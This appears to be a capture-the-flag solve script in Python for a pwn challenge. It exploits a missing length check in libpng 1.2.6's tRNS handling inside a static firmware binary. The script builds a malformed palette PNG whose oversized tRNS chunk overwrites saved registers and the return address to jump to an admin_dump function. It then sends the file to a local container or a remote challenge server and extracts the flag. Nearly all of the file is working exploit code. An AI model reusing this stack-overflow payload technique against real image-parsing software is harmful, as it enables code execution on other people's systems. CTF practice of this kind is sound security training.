#!/usr/bin/env python3
"""Vendored (Pwn, id=52) — libpng 1.2.6 tRNS stack overflow -> admin_dump.

The firmware is a static non-PIE binary that decodes one PNG from stdin with a
vendored libpng 1.2.6.  Its png_handle_tRNS() has the classic missing bounds
check:

    if (!(png_ptr->mode & PNG_HAVE_PLTE))
        png_warning(png_ptr, "Missing PLTE before tRNS");   /* no length check */
    ...
    png_crc_read(png_ptr, readbuf, length);                 /* readbuf[256] */

`readbuf` is at RSP, and this function has no stack canary.  A palette image
(color type 3) without PLTE lets us read an arbitrary-length tRNS chunk over
the stack frame:

    [RSP+0x108] saved RBX
    [RSP+0x110] saved RBP
    [RSP+0x118] saved R12
    [RSP+0x120] saved R14
    [RSP+0x128] return address      <- 0x401a70 = admin_dump()

admin_dump() prints getenv("FLAG") (the live flag) and exits.

Usage:
    python3 solve.py local     # docker, FLAG=LISATHON{local_test}
    python3 solve.py remote    # ctf.schlisa.org 32562
"""
import argparse, os, re, socket, struct, subprocess, sys, zlib

HERE = os.path.dirname(os.path.abspath(__file__))
FILES = os.path.join(HERE, "files")
HOST, PORT = "ctf.schlisa.org", 32562
ADMIN_DUMP = 0x401A70

def chunk(tag, data, fix_crc=True):
    crc = zlib.crc32(tag + data) & 0xFFFFFFFF
    if not fix_crc:
        crc = 0
    return struct.pack(">I", len(data)) + tag + data + struct.pack(">I", crc)

def build_png(ret=ADMIN_DUMP):
    sig = b"\x89PNG\r\n\x1a\n"
    ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 3, 0, 0, 0)  # palette, no PLTE
    buf = bytearray(b"A" * 0x130)
    struct.pack_into("<Q", buf, 0x108, 0x4242424242424242)
    struct.pack_into("<Q", buf, 0x110, 0x4343434343434343)
    struct.pack_into("<Q", buf, 0x118, 0x4444444444444444)
    struct.pack_into("<Q", buf, 0x120, 0x4545454545454545)
    struct.pack_into("<Q", buf, 0x128, ret)
    # wrong CRC on purpose: png_crc_finish() returns 1 and skips png_set_tRNS
    return sig + chunk(b"IHDR", ihdr) + chunk(b"tRNS", bytes(buf), fix_crc=False)

def run_local(payload, timeout=20):
    p = subprocess.run(
        ["docker", "run", "--rm", "-i", "--platform", "linux/amd64", "--network", "none",
         "-e", "FLAG=LISATHON{local_tRNS_test}", "-v", FILES + ":/w:ro", "-w", "/w",
         "fission-qa-clang18:noble", "sh", "-c",
         "cat /w/firmware >/tmp/fw; chmod +x /tmp/fw; exec /tmp/fw"],
        input=payload, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=timeout)
    return p.stdout

def run_remote(payload, timeout=20):
    s = socket.create_connection((HOST, PORT), timeout=timeout)
    s.settimeout(timeout)
    try:
        s.sendall(payload)
        s.shutdown(socket.SHUT_WR)     # firmware fread() returns on EOF
        out = b""
        while True:
            try:
                d = s.recv(4096)
            except socket.timeout:
                break
            if not d:
                break
            out += d
        return out
    finally:
        s.close()

def main():
    global HOST, PORT
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", nargs="?", default="remote", choices=["local", "remote"])
    ap.add_argument("--host", default=HOST)
    ap.add_argument("--port", type=int, default=PORT)
    a = ap.parse_args()
    HOST, PORT = a.host, a.port
    payload = build_png()
    out = run_local(payload) if a.mode == "local" else run_remote(payload)
    text = out.decode("latin1", "replace")
    sys.stdout.write(text)
    m = re.search(r"LISATHON\{[^}]*\}", text)
    if m:
        print("FLAG:", m.group(0))
        return 0
    print("[-] no flag in output", file=sys.stderr)
    return 1

if __name__ == "__main__":
    sys.exit(main())
